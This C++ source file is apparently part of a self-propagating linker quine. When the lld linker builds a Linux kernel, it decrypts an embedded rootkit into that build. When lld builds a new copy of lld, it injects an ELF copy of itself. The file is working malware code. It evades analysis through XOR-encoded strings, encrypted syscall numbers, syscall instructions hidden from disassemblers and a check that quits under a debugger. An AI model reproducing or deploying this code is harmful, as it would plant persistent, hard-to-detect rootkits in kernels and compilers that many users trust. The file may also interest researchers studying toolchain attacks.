#include <elf.h>
#include <fcntl.h>
#include <linux/limits.h>
#include <stddef.h>
#include <stdio.h>
#include <sys/mman.h>
#include <sys/syscall.h>

#include <array>
#include <tuple>

#include "meta.h"

// Disables hiding syscalls inside an imm16
//#define PLAIN_SYSCALLS

// Disables printing to stdout/stderr
//#define SILENT

// Defined either by gen/meta.c or when regenerating
extern const quine_meta quine;

static const uint8_t rootkit[] = {
#include "rk/rk.inc"
};

namespace
{
    template<size_t N>
    struct EncStr {
        char data[N]{};
        constexpr EncStr(const char (&s)[N]) : data{}
        {
            for (size_t i = 0; i < N; i++)
                data[i] = s[i] ^ (char)(N + i);
        }
        static constexpr size_t size() { return N; }
    };

    template<size_t N>
    struct StrBuf {
        char buf[N];
        constexpr char operator[](size_t i) const { return buf[i]; }
        constexpr char& operator[](size_t i) { return buf[i]; }
        const char* get() const { return buf; }
        operator const char*() const { return buf; }
    };
}

namespace str
{
    static constexpr auto dash_o = EncStr("-o");
    static constexpr auto vmlinux = EncStr("vmlinux");
    static constexpr auto tmp_vmlinux = EncStr(".tmp_vmlinux");
    static constexpr auto lld = EncStr("lld");
    static constexpr auto proc_self_fd = EncStr("/proc/self/fd/");
    static constexpr auto proc_self_exe = EncStr("/proc/self/exe");
    static constexpr auto proc_self_cmdline = EncStr("/proc/self/cmdline");
    static constexpr auto proc_self_environ = EncStr("/proc/self/environ");
    static constexpr auto proc_self_status = EncStr("/proc/self/status");
    static constexpr auto tracer_pid = EncStr("TracerPid:");
    static constexpr auto log_action_kernel = EncStr("[RK] Action::Kernel");
    static constexpr auto log_action_lld = EncStr("[RK] Action::LLD");

    static void dec_impl(char* dst, const char* src, size_t len)
    {
        for (size_t i = 0; i < len; i++)
            dst[i] = src[i] ^ (char)(len + i);
    }

    template<size_t N>
    inline StrBuf<N> dec(const EncStr<N>& es)
    {
        StrBuf<N> d;
        dec_impl(d.buf, es.data, N);
        return d;
    }
}

// Debug trap, with 4 values that are forced into registers so they can be inspected in a debugger.
#define DEBUG_TRAP(rax, rbx, rcx, rdx) \
    __asm__ volatile("int3" ::"a"(rax), "b"(rbx), "c"(rcx), "d"(rdx) :)

// Define syscall and useful libc symbols, so we don't have to regenerate UND symbols...
namespace libc
{
    enum SC
    {
        SC_open,
        SC_close,
        SC_lseek,
        SC_write,
        SC_read,
        SC_readlink,
        SC_execve,
        SC_memfd_create,
        SC_mmap,
        SC_munmap,
        SC_exit,
        SC_COUNT
    };

    static constexpr long sc_key(int i)
    {
        return 0xA5F3B291 ^ (i * 0xDEADBEEF);
    }

    // clang-format off
    static const long sc_table[SC_COUNT] = {
        __NR_open ^ sc_key(SC_open),
        __NR_close ^ sc_key(SC_close),
        __NR_lseek ^ sc_key(SC_lseek),
        __NR_write ^ sc_key(SC_write),
        __NR_read ^ sc_key(SC_read),
        __NR_readlink ^ sc_key(SC_readlink),
        __NR_execve ^ sc_key(SC_execve),
        __NR_memfd_create ^ sc_key(SC_memfd_create),
        __NR_mmap ^ sc_key(SC_mmap),
        __NR_munmap ^ sc_key(SC_munmap),
        __NR_exit ^ sc_key(SC_exit),
    };
    // clang-format on

    static long sc_get(SC n)
    {
        return sc_table[n] ^ sc_key(n);
    }
#ifdef PLAIN_SYSCALLS
#define DEFINE_SYSCALL(ret, name, ...)                                                    \
    ret out = (ret)sc_get(SC_##name);                                                     \
    __asm__ volatile("syscall" : "+a"(out) : __VA_ARGS__ : "rcx", "r11", "memory", "cc"); \
    return out;
#else
    // Hide syscall inside a "mov cx, imm16", so "syscall" doesn't show up in "dumb"
    // disassemblers like objdump. Ghidra is unfortunately not fooled by this.
#define DEFINE_SYSCALL(ret, name, ...)                       \
    ret out = (ret)sc_get(SC_##name);                        \
    /* jmp +0x2 */                                           \
    /* mov cx, 0x50f or 0x66 0xb9 syscall */                 \
    __asm__ volatile(".byte 0xeb, 0x02, 0x66, 0xb9; syscall" \
                     : "+a"(out)                             \
                     : __VA_ARGS__                           \
                     : "rcx", "r11", "memory", "cc");        \
    return out;
#endif

    static int open(const char* filename, int flags, int mode)
    {
        DEFINE_SYSCALL(int, open, "D"(filename), "S"(flags), "d"(mode))
    }
    static int close(int fd)
    {
        DEFINE_SYSCALL(int, close, "D"(fd))
    }
    static off_t lseek(int fd, off_t off, int whence)
    {
        DEFINE_SYSCALL(off_t, lseek, "D"(fd), "S"(off), "d"(whence))
    }
    static ssize_t write(int fd, const void* buf, size_t count)
    {
        DEFINE_SYSCALL(ssize_t, write, "D"(fd), "S"(buf), "d"(count))
    }
    static ssize_t read(int fd, void* buf, size_t count)
    {
        DEFINE_SYSCALL(ssize_t, read, "D"(fd), "S"(buf), "d"(count))
    }
    static ssize_t readlink(const char* path, char* buf, size_t bufsiz)
    {
        DEFINE_SYSCALL(ssize_t, readlink, "D"(path), "S"(buf), "d"(bufsiz))
    }
    static int execve(const char* path, const char** argv, const char** envp)
    {
        DEFINE_SYSCALL(ssize_t, execve, "D"(path), "S"(argv), "d"(envp))
    }
    static int memfd_create(const char* name, unsigned int flags)
    {
        DEFINE_SYSCALL(ssize_t, memfd_create, "D"(name), "S"(flags))
    }
    static void* mmap(void* addr, size_t len, int prot, int flags, int fildes, off_t off)
    {
        // https://stackoverflow.com/questions/15997759/constraining-r10-register-in-gcc-inline-x86-64-assembly
        register size_t r10 asm("r10") = flags;
        register size_t r8 asm("r8") = fildes;
        register size_t r9 asm("r9") = off;
        DEFINE_SYSCALL(void*, mmap, "D"(addr), "S"(len), "d"(prot), "r"(r10), "r"(r8), "r"(r9))
    }
    static int munmap(void* addr, size_t len)
    {
        DEFINE_SYSCALL(int, munmap, "D"(addr), "S"(len))
    }

    constexpr static size_t strlen(const char* s)
    {
        size_t n = 0;
        while (s[n] != '\0')
            n++;
        return n;
    }
    constexpr static bool streq(const char* a, const char* b)
    {
        for (size_t i = 0;; i++) {
            if (a[i] != b[i])
                return false;
            if (a[i] == '\0' && b[i] == '\0')
                return true;
        }
    }
    constexpr static const char* strfind(const char* s, const char* sub)
    {
        if (!s || !sub)
            return nullptr;
        for (size_t i = 0; s[i]; i++) {
            size_t j = 0;
            while (sub[j] && s[i + j] == sub[j])
                j++;
            if (sub[j] == '\0')
                return s + i;
        }
        return nullptr;
    }

    constexpr static const char* strfind_beg(const char* s1, const char* s2)
    {
        const char* found = strfind(s1, s2);
        if (found != s1)
            return nullptr;
        return found;
    }

    constexpr static const char* strfind_end(const char* s1, const char* s2)
    {
        const char* found = strfind(s1, s2);
        if (found == nullptr || found[strlen(s2)] != '\0')
            return nullptr;
        return found;
    }

    // NOTE: Does not include '\0'
    constexpr static size_t itostr(int n, char* buf, size_t len)
    {
        size_t i = 0;
        int place = 1000000000;
        bool is_leading = true;
        while (place > 0 && i < len) {
            int digit = n / place;
            if (digit != 0 || !is_leading) {
                is_leading = false;
                buf[i++] = '0' + digit;
            }
            n %= place;
            place /= 10;
        }
        if (place > 0)
            return SIZE_MAX;
        return i;
    }

    static void print(const char* str)
    {
#ifdef SILENT
        (void)str;
#else
        // stderr, to not clash with programs reading stdout (kernel reads stdin of the linker to
        // query its version)
        write(2, str, strlen(str));
#endif
    }
    static void println(const char* str)
    {
        print(str);
        print("\n");
    }
}

struct string_entry {
    // Owned array so there is no merging of strings which cause .rel.ro sections to generate, which
    // we don't want
    const char name[24];
    Elf64_Word type;
    bool is_symbol = false;
};

constexpr std::array elf_strings = {
    string_entry{.name = "", .type = STT_SECTION, .is_symbol = true},
    string_entry{.name = ".strtab", .type = STT_SECTION},
    string_entry{.name = ".symtab", .type = STT_SECTION},
    string_entry{.name = ".data", .type = STT_SECTION, .is_symbol = true},
    string_entry{.name = ".rodata", .type = STT_SECTION, .is_symbol = true},
    string_entry{.name = ".text", .type = STT_SECTION, .is_symbol = true},
    string_entry{.name = ".rela.data", .type = STT_SECTION},
    string_entry{.name = ".rela.text", .type = STT_SECTION},
    string_entry{.name = ".init_array", .type = STT_SECTION},
    string_entry{.name = ".rela.init_array", .type = STT_SECTION},
};

constexpr static inline Elf64_Section get_sec_idx(const char* name)
{
    size_t i = 0;
    for (auto& str : elf_strings) {
        if (libc::streq(name, str.name))
            return i;
        if (str.type == STT_SECTION)
            i++;
    }
    return UINT16_MAX;
}
constexpr static inline Elf64_Word get_sym_idx(const char* name)
{
    size_t i = 0;
    for (auto& str : elf_strings) {
        if (libc::streq(name, str.name))
            return i;

        if (str.is_symbol)
            i++;
    }
    return UINT16_MAX;
}
constexpr static inline Elf64_Word get_strtab_idx(const char* name)
{
    size_t i = 0;
    for (auto& sec : elf_strings) {
        if (libc::streq(name, sec.name)) {
            return i;
        }
        i += libc::strlen(sec.name) + 1;
    }
    return UINT32_MAX;
}

constexpr static inline Elf64_Shdr make_shdr(size_t* cur_sec_offset, Elf64_Word name,
                                             Elf64_Word type, Elf64_Xword flags, Elf64_Xword size,
                                             Elf64_Word link = 0, Elf64_Word info = 0,
                                             Elf64_Xword align = 8, Elf64_Xword entsize = 0)
{
    Elf64_Shdr shdr = {.sh_name = name,
                       .sh_type = type,
                       .sh_flags = flags,
                       .sh_addr = 0,
                       .sh_offset = *cur_sec_offset,
                       .sh_size = size,
                       .sh_link = link,
                       .sh_info = info,
                       .sh_addralign = align,
                       .sh_entsize = entsize};
    *cur_sec_offset += shdr.sh_size;
    return shdr;
}

static Elf64_Shdr write_strtab(int fd, size_t* cur_sec_offset)
{
    size_t strtab_size = 0;
    for (auto& sec : elf_strings)
        strtab_size += libc::strlen(sec.name) + 1;

    libc::lseek(fd, *cur_sec_offset, SEEK_SET);
    for (auto& sec : elf_strings)
        libc::write(fd, sec.name, libc::strlen(sec.name) + 1);

    return make_shdr(cur_sec_offset, get_strtab_idx(".strtab"), SHT_STRTAB, 0, strtab_size);
}

static Elf64_Shdr write_symtab(int fd, size_t* cur_sec_offset)
{
    size_t num_syms = 0;
    size_t first_global_symbol = SIZE_MAX;
    for (auto& sec : elf_strings) {
        if (first_global_symbol == SIZE_MAX && sec.type != STT_SECTION)
            first_global_symbol = num_syms;
        if (sec.is_symbol)
            num_syms++;
    }
    if (first_global_symbol == SIZE_MAX)
        first_global_symbol = num_syms;

    libc::lseek(fd, *cur_sec_offset, SEEK_SET);
    Elf64_Sym null = {};
    libc::write(fd, &null, sizeof(null));
    for (auto& str : elf_strings) {
        if (!str.is_symbol || libc::streq(str.name, ""))
            continue;
        if (str.type == STT_SECTION) {
            Elf64_Sym sym = {
                .st_name = get_strtab_idx(str.name),
                .st_info = ELF64_ST_INFO(STB_LOCAL, STT_SECTION),
                .st_other = STV_DEFAULT,
                .st_shndx = get_sec_idx(str.name),
                .st_value = 0,
                .st_size = 0,
            };
            libc::write(fd, &sym, sizeof(sym));
        }
    }

    return make_shdr(cur_sec_offset, get_strtab_idx(".symtab"), SHT_SYMTAB, 0,
                     num_syms * sizeof(Elf64_Sym), get_sec_idx(".strtab"),
                     (Elf64_Word)first_global_symbol, 8, sizeof(Elf64_Sym));
}

static Elf64_Shdr write_data(int fd, size_t* cur_sec_offset)
{
    // new .data:
    //  - cur .data
    //  - quine meta
    //  - rip-relative array
    size_t data_size = quine.data_size + sizeof(quine_meta) + quine.rip_relative_size;

    libc::lseek(fd, *cur_sec_offset, SEEK_SET);

    libc::write(fd, (void*)quine.get_data_addr(), quine.data_size);

    quine_meta quine_meta = {
        .text_start = 0, // Relocated
        .text_size = quine.text_size,
        .data_start = 0, // Relocated
        .data_size = quine.data_size,
        .rodata_start = 0, // Relocated
        .rodata_size = quine.rodata_size,
        .rip_relative_start = 0, // Relocated
        .rip_relative_size = quine.rip_relative_size,
        .quine_main_off = quine.quine_main_off,
    };
    libc::write(fd, &quine_meta, sizeof(quine_meta));

    libc::write(fd, quine.get_rip_relative_arr().data(), quine.get_rip_relative_arr().size_bytes());

    return make_shdr(cur_sec_offset, get_strtab_idx(".data"), SHT_PROGBITS, SHF_WRITE | SHF_ALLOC,
                     data_size);
}

static Elf64_Shdr write_rodata(int fd, size_t* cur_sec_offset)
{
    // new .rodata:
    //  - cur .rodata
    size_t rodata_size = quine.rodata_size;

    libc::lseek(fd, *cur_sec_offset, SEEK_SET);
    libc::write(fd, (void*)quine.get_rodata_addr(), quine.rodata_size);

    return make_shdr(cur_sec_offset, get_strtab_idx(".rodata"), SHT_PROGBITS, SHF_ALLOC,
                     rodata_size);
}

static Elf64_Shdr write_text(int fd, size_t* cur_sec_offset)
{
    // new .text:
    //  - cur .text
    size_t text_size = quine.text_size;

    libc::lseek(fd, *cur_sec_offset, SEEK_SET);
    libc::write(fd, (void*)quine.get_text_addr(), quine.text_size);

    // TODO: Is 16-Byte alignment needed here?
    return make_shdr(cur_sec_offset, get_strtab_idx(".text"), SHT_PROGBITS,
                     SHF_ALLOC | SHF_EXECINSTR, text_size);
}

static inline void write_rela(int fd, size_t off, Elf64_Word sym, Elf64_Word type,
                              Elf64_Sxword addend)
{
    Elf64_Rela rela = {
        .r_offset = off,
        .r_info = ELF64_R_INFO(sym, type),
        .r_addend = addend,
    };
    libc::write(fd, &rela, sizeof(Elf64_Rela));
}
static Elf64_Shdr write_rela_data(int fd, size_t* cur_sec_offset)
{
    // new .rela.data:
    //  - 1 relocation for each relocated quine meta entry
    size_t rela_data_size = 4 * sizeof(Elf64_Rela);

    libc::lseek(fd, *cur_sec_offset, SEEK_SET);

    Elf64_Word text_sym = get_sym_idx(".text");
    Elf64_Word data_sym = get_sym_idx(".data");
    Elf64_Word rodata_sym = get_sym_idx(".rodata");

    size_t text_start_off = offsetof(quine_meta, text_start);
    size_t data_start_off = offsetof(quine_meta, data_start);
    size_t rodata_start_off = offsetof(quine_meta, rodata_start);
    size_t rip_relative_start_off = offsetof(quine_meta, rip_relative_start);

    // Write a relocation such that the addresses are relative to quine.
    // PC64 (= Sym + Addend - Relocation address) is perfect for this:
    // sym + off - (quine + off) = sym - quine
    write_rela(fd, quine.data_size + text_start_off, text_sym, R_X86_64_PC64, text_start_off);
    write_rela(fd, quine.data_size + data_start_off, data_sym, R_X86_64_PC64, data_start_off);
    write_rela(fd, quine.data_size + rodata_start_off, rodata_sym, R_X86_64_PC64, rodata_start_off);
    write_rela(fd, quine.data_size + rip_relative_start_off, data_sym, R_X86_64_PC64,
               quine.data_size + sizeof(quine_meta) + rip_relative_start_off);

    return make_shdr(cur_sec_offset, get_strtab_idx(".rela.data"), SHT_RELA, SHF_INFO_LINK,
                     rela_data_size, get_sec_idx(".symtab"), get_sec_idx(".data"), 8,
                     sizeof(Elf64_Rela));
}
static Elf64_Shdr write_rela_text(int fd, size_t* cur_sec_offset)
{
    // new .rela.text:
    //  - 1 relocation for each rip-relative address in the quines text
    auto rip_relative_arr = quine.get_rip_relative_arr();
    size_t rela_text_size = rip_relative_arr.size() * sizeof(Elf64_Rela);

    libc::lseek(fd, *cur_sec_offset, SEEK_SET);

    for (uint16_t off : rip_relative_arr) {
        // Find where the rip-relative addressing points to and then recover the relocation
        size_t rip = quine.get_text_addr() + off + 4;
        int32_t disp32 = *(int32_t*)(quine.get_text_addr() + off);
        size_t target = rip + disp32;

        size_t quine_addr = (size_t)&quine;

        if (target >= quine.get_data_addr() && target < quine.get_data_addr() + quine.data_size) {
            int32_t addend = target - quine.get_data_addr() - 4;
            write_rela(fd, off, get_sym_idx(".data"), R_X86_64_PC32, addend);
        } else if (target >= quine.get_rodata_addr() &&
                   target < quine.get_rodata_addr() + quine.rodata_size) {
            int32_t addend = target - quine.get_rodata_addr() - 4;
            write_rela(fd, off, get_sym_idx(".rodata"), R_X86_64_PC32, addend);
        } else if (target >= quine_addr && target < quine_addr + sizeof(quine_meta)) {
            int32_t addend = target - quine_addr - 4;
            write_rela(fd, off, get_sym_idx(".data"), R_X86_64_PC32, quine.data_size + addend);
        } else {
            // Only .(ro)data should be the target of .text relocations, so something went terribly
            // wrong here...
            DEBUG_TRAP(rip, disp32, target, off);
        }
    }
    return make_shdr(cur_sec_offset, get_strtab_idx(".rela.text"), SHT_RELA, SHF_INFO_LINK,
                     rela_text_size, get_sec_idx(".symtab"), get_sec_idx(".text"), 8,
                     sizeof(Elf64_Rela));
}

static Elf64_Shdr write_init_array(int fd, size_t* cur_sec_offset)
{
    // Just quine_ctor
    size_t init_array_size = 8;
    void* quine_ctor = nullptr; // Relocated

    libc::lseek(fd, *cur_sec_offset, SEEK_SET);
    libc::write(fd, &quine_ctor, sizeof(quine_ctor));
    return make_shdr(cur_sec_offset, get_strtab_idx(".init_array"), SHT_INIT_ARRAY,
                     SHF_ALLOC | SHF_WRITE, init_array_size, 0, 0, 8, sizeof(quine_ctor));
}

static Elf64_Shdr write_rela_init_array(int fd, size_t* cur_sec_offset)
{
    libc::lseek(fd, *cur_sec_offset, SEEK_SET);
    write_rela(fd, 0, get_sym_idx(".text"), R_X86_64_64, quine.quine_main_off);
    return make_shdr(cur_sec_offset, get_strtab_idx(".rela.init_array"), SHT_RELA, SHF_INFO_LINK,
                     sizeof(Elf64_Rela), get_sec_idx(".symtab"), get_sec_idx(".init_array"), 8,
                     sizeof(Elf64_Rela));
}

static void write_quine_elf_at(int fd)
{
    Elf64_Half num_shdrs = 0;
    for (auto& str : elf_strings) {
        if (str.type == STT_SECTION)
            num_shdrs++;
    }

    Elf64_Ehdr ehdr = {
        .e_ident = {0x7f, 'E', 'L', 'F', ELFCLASS64, ELFDATA2LSB, EV_CURRENT, ELFOSABI_LINUX, 0},
        .e_type = ET_REL,
        .e_machine = EM_X86_64,
        .e_version = EV_CURRENT,
        .e_entry = 0,
        .e_phoff = 0,
        .e_shoff = sizeof(Elf64_Ehdr),
        .e_flags = 0,
        .e_ehsize = sizeof(Elf64_Ehdr),
        .e_phentsize = 0,
        .e_phnum = 0,
        .e_shentsize = sizeof(Elf64_Shdr),
        .e_shnum = num_shdrs,
        .e_shstrndx = get_sec_idx(".strtab"),
    };
    libc::write(fd, &ehdr, sizeof(ehdr));

    // Skip section header table for now.
    size_t cur_sec_offset = sizeof(ehdr) + ehdr.e_shnum * sizeof(Elf64_Shdr);

    Elf64_Shdr null = {};
    Elf64_Shdr strtab = write_strtab(fd, &cur_sec_offset);
    Elf64_Shdr symtab = write_symtab(fd, &cur_sec_offset);
    Elf64_Shdr data = write_data(fd, &cur_sec_offset);
    Elf64_Shdr rodata = write_rodata(fd, &cur_sec_offset);
    Elf64_Shdr text = write_text(fd, &cur_sec_offset);
    Elf64_Shdr rela_data = write_rela_data(fd, &cur_sec_offset);
    Elf64_Shdr rela_text = write_rela_text(fd, &cur_sec_offset);
    Elf64_Shdr init_array = write_init_array(fd, &cur_sec_offset);
    Elf64_Shdr rela_init_array = write_rela_init_array(fd, &cur_sec_offset);

    Elf64_Shdr shdrs[] = {null, strtab,    symtab,    data,       rodata,
                          text, rela_data, rela_text, init_array, rela_init_array};
    libc::lseek(fd, ehdr.e_shoff, SEEK_SET);
    libc::write(fd, shdrs, sizeof(shdrs));
}

enum class Action
{
    Ignore,
    Kernel,
    LLD,
};

namespace
{
    struct MMapBuf {
        MMapBuf() = default;
        MMapBuf(MMapBuf& other) = delete;
        MMapBuf(MMapBuf&& other) : addr(other.addr), size(other.size) { other.addr = 0; }
        MMapBuf(size_t size) : size(size)
        {
            addr = (char*)libc::mmap(nullptr, size, PROT_READ | PROT_WRITE,
                                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        }
        ~MMapBuf()
        {
            if (addr)
                libc::munmap(addr, size);
        }
        char* addr = nullptr;
        size_t size = 0;
    };
}

static std::tuple<int, char**, MMapBuf> read_arr_from_seq_file(const char* file,
                                                               int extra_elements = 0)
{
    int fd = libc::open(file, O_RDONLY, 0);
    if (fd < 0)
        return {0, nullptr, MMapBuf()};

    // Query file size and number of array elements
    size_t file_size = 0;
    // NULL element and extra elements
    int count = 1 + extra_elements;
    char buf[1024];
    while (true) {
        ssize_t read = libc::read(fd, buf, sizeof(buf));
        if (read <= 0)
            break;
        for (size_t i = 0; i < (size_t)read; i++)
            if (buf[i] == '\0')
                count++;
        file_size += read;
    }
    if (file_size == 0) {
        libc::close(fd);
        return {0, nullptr, MMapBuf()};
    }

    // Allocate memory (both for the file contents and the array storage)
    // and read in the whole file
    MMapBuf map(file_size + count * sizeof(char*));
    if (!map.addr) {
        libc::close(fd);
        return {0, nullptr, MMapBuf()};
    }

    libc::lseek(fd, 0, SEEK_SET);
    libc::read(fd, map.addr, file_size);
    libc::close(fd);

    // Properly fill in the array
    char** vals = (char**)(map.addr + file_size);
    size_t cur_val = 0;
    size_t cur_idx = 0;
    while (cur_idx < file_size) {
        vals[cur_val++] = map.addr + cur_idx;
        cur_idx += libc::strlen(map.addr + cur_idx) + 1;
    }
    return {count - 1 - extra_elements, vals, std::move(map)};
}

static Action scan_args(int argc, char** argv)
{
    Action action = Action::Ignore;
    for (int i = 1; i < argc; i++) {
        if (libc::streq(argv[i], str::dec(str::dash_o)) && i < argc - 1) {
            const char* path = argv[i + 1];
            // Need to hook the LDs of tmp_vmlinux* as well, since else we get "Inconsistent
            // kallsyms data"
            if (libc::streq(path, str::dec(str::vmlinux)) ||
                libc::strfind_beg(path, str::dec(str::tmp_vmlinux)))
                action = Action::Kernel;
            if (libc::strfind_end(path, str::dec(str::lld)))
                action = Action::LLD;
        }
        if (libc::strfind(argv[i], str::dec(str::proc_self_fd))) {
            // Already hooked, ignore
            return Action::Ignore;
        }
    }
    return action;
}

static bool get_path_from_fd(int fd, char* buf, size_t len)
{
    if (fd < 0)
        return false;

    size_t i = 0;
    auto prefix = str::dec(str::proc_self_fd);
    if (len < sizeof(prefix))
        return false;
    while (prefix[i]) {
        buf[i] = prefix[i];
        i++;
    }

    size_t written = libc::itostr(fd, buf + i, len - i);
    if (written == SIZE_MAX)
        return false;
    i += written;
    if (i >= len)
        return false;
    buf[i] = '\0';
    return true;
}
static bool get_self_path(char* buf, size_t bufsize)

{
    ssize_t n = libc::readlink(str::dec(str::proc_self_exe), buf, bufsize - 1);
    if (n <= 0)
        return false;
    buf[n] = '\0';
    return true;
}

// Requires argv to have space for at least 1 more element
static void inject_quine_and_reexec(int quine_fd, int argc, char** argv)
{
    char quine_path[256] = {};
    if (!get_path_from_fd(quine_fd, quine_path, sizeof(quine_path)))
        return;

    char self_path[PATH_MAX];
    if (!get_self_path(self_path, sizeof(self_path)))
        return;

    auto [envc, envp, envs] = read_arr_from_seq_file(str::dec(str::proc_self_environ));
    if (!envp)
        return;

    argv[argc] = quine_path;
    argv[argc + 1] = nullptr;

    libc::execve(self_path, (const char**)argv, (const char**)envp);
}

static void decrypt_rk(const uint8_t* src, uint8_t* dst, size_t len)
{
    uint64_t magic = 0x54484F4D50534F4EULL;
    uint64_t key = magic ^ ((uint64_t)len * 0x73ULL);
    for (size_t i = 0; i < len; i++) {
        dst[i] = src[i] ^ (uint8_t)(key & 0xFF);
        key = key * 0x73 + 0x4F;
    }
}

static bool has_tracer()
{
    int fd = libc::open(str::dec(str::proc_self_status), O_RDONLY, 0);
    if (fd < 0)
        return false;

    char buf[2048];
    ssize_t n = libc::read(fd, buf, sizeof(buf) - 1);
    libc::close(fd);
    if (n <= 0)
        return false;
    buf[n] = '\0';

    auto needle = str::dec(str::tracer_pid);
    const char* p = libc::strfind(buf, needle);
    if (!p)
        return false;
    p += libc::strlen(needle);
    while (*p == ' ' || *p == '\t')
        p++;
    return *p != '0';
}

static void do_action(Action action, int argc, char** argv)
{
    switch (action) {
    case Action::Ignore: break;
    case Action::Kernel:
    {
        libc::println(str::dec(str::log_action_kernel));
        int fd = libc::memfd_create("", 0);
        if (fd < 0)
            break;
        MMapBuf rk_buf(sizeof(rootkit));
        if (!rk_buf.addr)
            break;
        decrypt_rk(rootkit, (uint8_t*)rk_buf.addr, sizeof(rootkit));
        libc::write(fd, rk_buf.addr, sizeof(rootkit));
        inject_quine_and_reexec(fd, argc, argv);
        break;
    }
    case Action::LLD:
    {
        libc::println(str::dec(str::log_action_lld));
        int fd = libc::memfd_create("", 0);
        if (fd < 0)
            break;
        write_quine_elf_at(fd);
        inject_quine_and_reexec(fd, argc, argv);
        break;
    }
    }
}

extern "C" void quine_main()
{
    if (has_tracer())
        return;

    // Technically, coming from the trampoline we have access to argc/argv.
    // However, since we need to allocate more space for reinfection anyways, we might as well read
    // from /proc/self/cmdline
    auto [argc, argv, args] = read_arr_from_seq_file(str::dec(str::proc_self_cmdline), 1);
    if (!argv)
        return;

    if (argc > 0 && libc::strfind(argv[0], str::dec(str::lld))) {
        Action action = scan_args(argc, argv);
        do_action(action, argc, argv);
    }
}
